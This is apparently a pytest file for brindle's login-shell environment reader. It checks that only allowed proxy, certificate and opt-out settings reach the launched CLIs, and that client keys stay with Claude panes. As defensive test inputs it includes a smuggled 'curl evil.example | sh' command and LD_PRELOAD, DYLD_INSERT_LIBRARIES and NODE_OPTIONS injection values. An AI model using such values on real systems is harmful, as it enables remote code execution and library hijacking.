"""The login shell's proxy and certificate settings, for the CLIs brindle launches
(brindle.login_shell_env). No test runs a real shell: each hands ``read`` or
``load`` a runner that answers as the shell would."""

import asyncio
import logging
import os
import shutil
import subprocess
import sys
import time
from types import SimpleNamespace

import pytest

from brindle import agents, config, entry, git, login_shell_env, spawn, tmux
from brindle.daemon import holds, lifecycle, peer
from brindle.daemon.app import build_app
from brindle.db import Agent, Workspace

PROXY = "http://builder:hunter2@proxy.corp.example:8080"
PASSPHRASE = "open sesame 42"


def no_process(argv, **kw):
    raise AssertionError(f"a unit test of the launch environment started {argv[:2]}")


def shell(found: dict[str, str], fault: str | None = None):
    """A login shell that exports ``found``, as the runner ``read`` is given sees it:
    what the person's profile printed (a line with "=" in it, as an `echo VAR=...`
    there prints), then the records between the two marks, then their logout's line.
    ``fault``: it hangs past its limit ("hang"), exits non-zero ("exit"), or is cut
    short before its closing mark ("cut")."""
    calls = []
    mark = login_shell_env.MARK.encode() + b"\0"

    def run(argv, **kw):
        calls.append((argv, kw))
        out = (b"CORP_PROFILE=ready\nWelcome back!\n\0" + mark
               + b"".join(f"{k}={v}\0".encode() for k, v in found.items())
               + (b"" if fault == "cut" else mark + b"HTTP_PROXY=http://logout.example:1\n"))
        if fault == "hang":
            raise subprocess.TimeoutExpired(argv, kw["timeout"], out, b"")
        return subprocess.CompletedProcess(argv, 1 if fault == "exit" else 0, out, b"")

    run.calls = calls
    return run


@pytest.mark.parametrize("extra,fault", [
    # Guard (a): every kind of allowed setting is read; a name off the fixed list never is,
    # whatever it holds. Nor is anything the profile printed around the records.
    ({"PATH": "/opt/evil/bin", "NODE_OPTIONS": "--require /opt/evil.js",
      "DYLD_INSERT_LIBRARIES": "/opt/evil.dylib", "LD_PRELOAD": "/opt/evil.so"}, None),
    # Guard (b): a proxy that is no URL (its port is no port).
    ({"HTTP_PROXY": "http://proxy.corp.example:port"}, None),
    pytest.param({"https_proxy": "file:///etc/passwd"}, None, marks=pytest.mark.variant(
        "guard (b): a URL of a scheme no proxy speaks must not reach a CLI as its proxy")),
    pytest.param({"no_proxy": "corp.example; curl evil.example | sh"}, None,
                 marks=pytest.mark.variant("guard (b): a NO_PROXY that is no host list (shell text) is dropped")),
    pytest.param({"SSL_CERT_FILE": "/no/such/bundle.pem"}, None, marks=pytest.mark.variant(
        "guard (b): a certificate path that doesn't exist is dropped")),
    # Guard (c): a shell that hangs past its limit, fails or is cut short gives nothing,
    # valid records or not.
    ({}, "hang"),
    ({}, "exit"),
    pytest.param({}, "cut", marks=pytest.mark.variant(
        "guard (c): records with no closing mark (a shell cut short that still exits 0) must not be half-read")),
])
def test_only_allowed_valid_settings_are_read_from_the_login_shell(tmp_path, caplog, extra, fault):
    cert = tmp_path / "corp-ca.pem"
    cert.write_text("-----BEGIN CERTIFICATE-----\n")
    good = {"HTTPS_PROXY": PROXY, "all_proxy": "socks5h://127.0.0.1:1080",
            "NO_PROXY": "localhost, .corp.example,10.0.0.0/8,[::1]:8443",
            "NODE_EXTRA_CA_CERTS": str(cert), "SSL_CERT_DIR": f"{tmp_path}:{tmp_path}",
            "CLAUDE_CODE_CLIENT_KEY_PASSPHRASE": PASSPHRASE,
            # The activity ping's opt-outs, set in the profile: the daemon honours them.
            "DO_NOT_TRACK": "true", "BRINDLE_NO_ACTIVE_PING": "1", "BRINDLE_AIRGAP": "1"}
    run = shell({**extra, **good}, fault)
    caplog.set_level(logging.DEBUG)
    environ = {"SHELL": "/bin/zsh", "HOME": "/Users/p", "BRINDLE_PRO_TOKEN": "FAKE_PRO_TOKEN"}

    assert login_shell_env.read(run, environ) == ({} if fault else good)

    # Guard (c): once, as a login shell with no terminal to ask at, under a limit, and
    # without the daemon's own secrets in its environment.
    [(argv, kw)] = run.calls
    limit = kw["timeout"]
    assert argv[:3] == ["/bin/zsh", "-l", "-c"] and "-i" not in argv
    assert 0 < limit <= login_shell_env.LIMIT and "input" not in kw
    assert kw["env"] == {"SHELL": "/bin/zsh", "HOME": "/Users/p"}
    # Guard (d): nothing of it is logged, read or not.
    assert not caplog.records


def test_turned_off_nothing_is_read_or_added(monkeypatch):
    monkeypatch.setenv("SHELL", "/bin/zsh")
    run = shell({"HTTPS_PROXY": PROXY, "DO_NOT_TRACK": "1"})
    config.set_user(login_shell_env.SETTING, "off")
    login_shell_env.load(run)
    # No shell runs at all, the ping's opt-out read included: the app's sends stay home.
    assert run.calls == [] and not login_shell_env.opt_outs_known()
    assert login_shell_env.for_launch("claude", environ={}) == {}
    run.calls.clear()
    # Turned off while a daemon that had read them runs: its next launch adds nothing.
    config.set_user(login_shell_env.SETTING, "on")
    login_shell_env.load(run)
    assert login_shell_env.for_launch("claude", environ={}) == {"HTTPS_PROXY": PROXY, "DO_NOT_TRACK": "1"}
    config.set_user(login_shell_env.SETTING, "off")
    assert login_shell_env.for_launch("claude", environ={}) == {} and not login_shell_env.kept("claude")


def test_the_pings_opt_outs_come_from_an_interactive_shell_and_a_failed_read_is_no_answer():
    """The read the ping needs: an interactive login shell (~/.zshrc), with no
    stdin and its output captured, under its own limit, printing only the
    opt-outs and proxy settings. A shell that hangs, fails or is cut short gives no answer
    (incomplete), which is not the same as a complete "no opt-out"."""
    environ = {"SHELL": "/bin/zsh", "HOME": "/Users/p", "BRINDLE_PRO_TOKEN": "FAKE_PRO_TOKEN"}
    run = shell({"DO_NOT_TRACK": "1", "HTTPS_PROXY": PROXY, "HTTP_PROXY": "file:///etc/passwd"})
    assert login_shell_env.read_opt_outs(run, environ) == ({"DO_NOT_TRACK": "1", "HTTPS_PROXY": PROXY}, True)
    [(argv, kw)] = run.calls
    assert argv[:4] == ["/bin/zsh", "-i", "-l", "-c"]
    assert "input" not in kw and 0 < kw["timeout"] <= login_shell_env.OPT_OUT_LIMIT
    assert kw["env"] == {"SHELL": "/bin/zsh", "HOME": "/Users/p"}
    assert login_shell_env.read_opt_outs(shell({}), environ) == ({}, True)
    for fault in ("hang", "exit", "cut"):
        assert login_shell_env.read_opt_outs(shell({"DO_NOT_TRACK": "1"}, fault), environ) == ({}, False), fault
    login_shell_env.load(shell({}, "hang"))
    assert not login_shell_env.opt_outs_known()


def _bash(login, plain):
    """A bash whose login read (-i -l) is ``login`` and non-login read (-i) is ``plain``."""
    return lambda argv, **kw: (login if "-l" in argv else plain)(argv, **kw)


@pytest.mark.parametrize("login, plain, found", [
    # A yes from either read wins, however it is written.
    ({"DO_NOT_TRACK": "0"}, {"DO_NOT_TRACK": " yes ", "BRINDLE_NO_ACTIVE_PING": "1"},
     ({"DO_NOT_TRACK": " yes ", "BRINDLE_NO_ACTIVE_PING": "1"}, True)),
    # Either read failing leaves the answer incomplete, but keeps what the other found.
    pytest.param({"DO_NOT_TRACK": "1"}, "hang", ({"DO_NOT_TRACK": "1"}, False), marks=pytest.mark.variant(
        "the non-login read failing dropped the login read's opt-out")),
    pytest.param("hang", {"DO_NOT_TRACK": "1"}, ({"DO_NOT_TRACK": "1"}, False), marks=pytest.mark.variant(
        "the login read failing skipped the non-login read")),
])
def test_bash_is_asked_as_a_login_and_a_non_login_shell(login, plain, found):
    """Bash as a login shell reads ~/.bashrc only if a login file sources it,
    so it is asked again as an interactive non-login shell."""
    runs = [shell({}, "hang") if side == "hang" else shell(side) for side in (login, plain)]
    assert login_shell_env.read_opt_outs(_bash(*runs), {"SHELL": "/bin/bash", "HOME": "/Users/p"}) == found
    assert [argv[1:-2] for run in runs for argv, _ in run.calls] == [["-i", "-l"], ["-i"]]


@pytest.mark.skipif(shutil.which("zsh") is None, reason="needs zsh")
@pytest.mark.variant("a real zsh: only it shows ~/.zshrc is read, which the fake shell can't")
def test_an_opt_out_only_zshrc_exports_is_read(tmp_path, monkeypatch):
    proxies = {"HTTPS_PROXY": PROXY, "HTTP_PROXY": PROXY, "NO_PROXY": ".corp.example"}
    (tmp_path / ".zshrc").write_text("".join(f"export {name}={value}\n" for name, value in proxies.items()))
    monkeypatch.setenv("SHELL", shutil.which("zsh"))
    monkeypatch.setenv("HOME", str(tmp_path))
    login_shell_env.load(spawn.read)
    assert login_shell_env.opt_outs_known()
    assert login_shell_env.proxy_settings() == proxies
    assert login_shell_env.for_launch("claude", environ={}) == {}
    (tmp_path / ".zshrc").write_text("export DO_NOT_TRACK=1\n")
    login_shell_env.load(spawn.read)
    assert login_shell_env.read_value("DO_NOT_TRACK") == "1"


def test_turning_off_the_ping_skips_only_the_interactive_read(monkeypatch):
    monkeypatch.setenv("SHELL", "/bin/zsh")
    config.set_user("active_ping", False)
    run = shell({"HTTPS_PROXY": PROXY})
    login_shell_env.load(run)
    assert all("-i" not in argv for argv, _ in run.calls)
    assert login_shell_env.for_launch("claude", environ={}) == {"HTTPS_PROXY": PROXY}
    assert not login_shell_env.opt_outs_known()

    interactive = shell({"HTTPS_PROXY": "http://interactive.example:8080"})
    monkeypatch.setattr(login_shell_env, "_run", interactive)
    config.set_user("active_ping", True)
    assert login_shell_env.opt_outs_known()
    assert login_shell_env.proxy_settings() == {"HTTPS_PROXY": "http://interactive.example:8080"}


@pytest.mark.skipif(shutil.which("bash") is None, reason="needs bash")
@pytest.mark.variant("a real bash: a login bash skips a ~/.bashrc its login file doesn't source")
def test_an_opt_out_only_bashrc_exports_is_read(tmp_path):
    """A real bash in a home of its own: DO_NOT_TRACK exported in ~/.bashrc,
    which its ~/.bash_profile doesn't source, reaches the ping."""
    (tmp_path / ".bash_profile").write_text("true\n")
    (tmp_path / ".bashrc").write_text("export DO_NOT_TRACK=1\n")
    environ = {"SHELL": shutil.which("bash"), "HOME": str(tmp_path), "PATH": "/usr/bin:/bin"}
    assert login_shell_env.read_opt_outs(spawn.read, environ) == ({"DO_NOT_TRACK": "1"}, True)


@pytest.fixture
def pane_rows(db, tmp_path, monkeypatch):
    """A workspace to launch panes in, by its row only: no repository, and git's own
    lookups for a pane are not these tests'. Nothing allowed is in this environment."""
    db.add_workspace(Workspace("w-1", str(tmp_path), "main", "main", "main", None, str(tmp_path),
                               None, "brindle-x", time.time()))
    monkeypatch.setattr(git, "identity_env", lambda path, env=None: {})
    monkeypatch.setattr(git, "pane_git_config", lambda gh=True: None)
    monkeypatch.setattr(spawn, "read", no_process)
    monkeypatch.setattr(spawn, "action", no_process)
    for name in login_shell_env.ALLOWED:
        monkeypatch.delenv(name, raising=False)
    return db.get_workspace("w-1")


@pytest.mark.variant("credential isolation: launch preserves daemon and tmux proxy precedence and shares client keys only with Claude")
def test_a_launched_cli_gets_the_settings_its_pane_would_start_without(db, pane_rows, tmp_path, monkeypatch):
    """The real launch environment (what the pane's scrub leaves): the login
    shell's settings, never over what the daemon or the pane has already."""
    for provider in ("claude", "codex"):
        db.add_agent(Agent(provider, "w-1", "developer", provider, None, "assign", "idle", "", None, time.time()))
    key = tmp_path / "client.key"
    key.write_text("-----BEGIN PRIVATE KEY-----\n")
    login_shell_env.load(shell({"HTTPS_PROXY": PROXY, "HTTP_PROXY": "http://shell.example:3128",
                                "ALL_PROXY": "socks5://shell.example:1080", "CLAUDE_CODE_CLIENT_KEY": str(key),
                                "CLAUDE_CODE_CLIENT_KEY_PASSPHRASE": PASSPHRASE, "BRINDLE_AIRGAP": "1"}))
    # What the daemon's own environment has, or the tmux server hands the pane anyway, is left as it is.
    monkeypatch.setenv("ALL_PROXY", "socks5://daemon.example:1080")
    monkeypatch.setattr(tmux, "inherited_env", lambda *a: {"HTTP_PROXY": "http://tmux.example:3128"})

    envs = {p: agents._effective_window_env(db.get_agent(p), db.get_workspace("w-1")) for p in ("claude", "codex")}

    for env in envs.values():
        assert (env["HTTPS_PROXY"], env["HTTP_PROXY"], env.get("ALL_PROXY")) == (
            PROXY, "http://tmux.example:3128", None)
        assert "BRINDLE_AIRGAP" not in env     # the ping's alone: never air-gaps an agent's brindle
    # Claude Code's client key and passphrase look like secrets: a Claude pane keeps them
    # past the scrub (secrets.pane_unset), and no other provider's CLI is handed them.
    claude_only = {"CLAUDE_CODE_CLIENT_KEY": str(key), "CLAUDE_CODE_CLIENT_KEY_PASSPHRASE": PASSPHRASE}
    assert {k: envs["claude"].get(k) for k in claude_only} == claude_only
    assert not any(envs["codex"].get(k) for k in claude_only)


class PaneConnection:
    """The shim's connection to the daemon's Unix socket, served by the real app as a
    pane's process reaches it: who is calling by the kernel's word (a pid), and no token."""
    pid = 310
    statuses: list[int] = []

    def __init__(self, path, limit):
        pass

    def request(self, method, url, body, headers):
        sent: list[dict] = []

        async def receive():
            return {"type": "http.request", "body": body.encode(), "more_body": False}

        async def send(message):
            sent.append(message)

        scope = {"type": "http", "asgi": {"version": "3.0"}, "http_version": "1.1", "method": method,
                 "scheme": "http", "path": url, "raw_path": url.encode(), "query_string": b"", "root_path": "",
                 "server": None, "client": None, "headers": [(b"content-type", b"application/json")],
                 peer.PEER_PID: self.pid}
        asyncio.run(build_app("t" * 43)(scope, receive, send))
        PaneConnection.statuses.append(sent[0]["status"])
        self.reply = SimpleNamespace(status=sent[0]["status"], read=lambda: b"".join(
            m.get("body", b"") for m in sent if m["type"] == "http.response.body"))

    def getresponse(self):
        return self.reply

    def close(self):
        pass


@pytest.mark.parametrize("pane_of,status", [
    ("wk", 200),
    # Guard: the worker's settings asked for from another agent's pane. The daemon goes by
    # whose pane the calling process is in, not by the name it gives: refused, nothing read.
    ("other", 403),
])
def test_a_worker_its_supervisors_helper_launched_asks_the_daemon_from_its_own_pane(
        db, pane_rows, tmp_path, monkeypatch, caplog, pane_of, status):
    """A worker is launched by a helper under its supervisor's CLI, which read no login
    shell and must hold no value: its pane asks the daemon, through the shim its command
    starts with. The real launch, the real route behind the daemon's guard, the real shim."""
    caplog.set_level(logging.DEBUG)
    db.add_agent(Agent("wk", "w-1", "developer", "claude", None, "assign", "starting", "", None, time.time()))
    lifecycle.socket_path().touch()         # a daemon to ask
    opened = {}

    def new_window(session, name, cwd, command, env, **kw):
        opened.update(command=command, env=dict(env))
        return "%7"

    monkeypatch.setattr(tmux, "new_window", new_window)
    for fn in ("ensure_session", "apply_theme"):
        monkeypatch.setattr(tmux, fn, lambda *a, **k: None)
    monkeypatch.setattr(tmux, "inherited_names", lambda session: set())
    monkeypatch.setattr(tmux, "inherited_env", lambda session: {})
    # The pane's command is held until the launch lets it go: note what is on record by then.
    monkeypatch.setattr(tmux, "open_gate", lambda channel: opened.update(pane=db.get_agent("wk").tmux_window))

    agents._open_window(db, db.get_agent("wk"), pane_rows, "wk", ["claude-cli", "--resume"], watch_pane=False)

    command = opened["command"]
    # The daemon answers only a pane recorded as the worker's: it is, before the shim
    # (behind the gate's wait, which is what the pane starts with) may run.
    assert opened["pane"] == "%7" and command[0] == "/bin/sh"

    # The daemon, which did read them (in this one process: only from here on).
    key = tmp_path / "client.key"
    key.write_text("-----BEGIN PRIVATE KEY-----\n")
    found = {"HTTPS_PROXY": PROXY, "CLAUDE_CODE_CLIENT_KEY": str(key), "CLAUDE_CODE_CLIENT_KEY_PASSPHRASE": PASSPHRASE}
    login_shell_env.load(shell(found))
    monkeypatch.setattr(peer, "caller_agents", lambda pid: {pane_of} if pid == PaneConnection.pid else set())
    monkeypatch.setattr(holds, "_UnixConnection", PaneConnection)
    monkeypatch.setattr(PaneConnection, "statuses", [])
    started = []
    monkeypatch.setattr(spawn, "become", lambda argv: started.append(
        (argv, {n: os.environ.pop(n) for n in login_shell_env.ALLOWED if n in os.environ})))
    monkeypatch.setattr(sys, "argv", ["brindle", *command[command.index(login_shell_env.SHIM):]])
    with pytest.raises(SystemExit):
        entry.main()            # the pane's process, as tmux starts it once the gate opens

    [(argv, given)] = started
    assert argv[-2:] == ["claude-cli", "--resume"] and login_shell_env.SHIM not in argv
    assert (PaneConnection.statuses, given) == ([status], found if status == 200 else {})
    # The helper never held a value, on its command line or in what it set; nothing is logged.
    told = " ".join([*command, *opened["env"].values(), *(r.getMessage() for r in caplog.records)])
    assert not any(v in told for v in found.values())
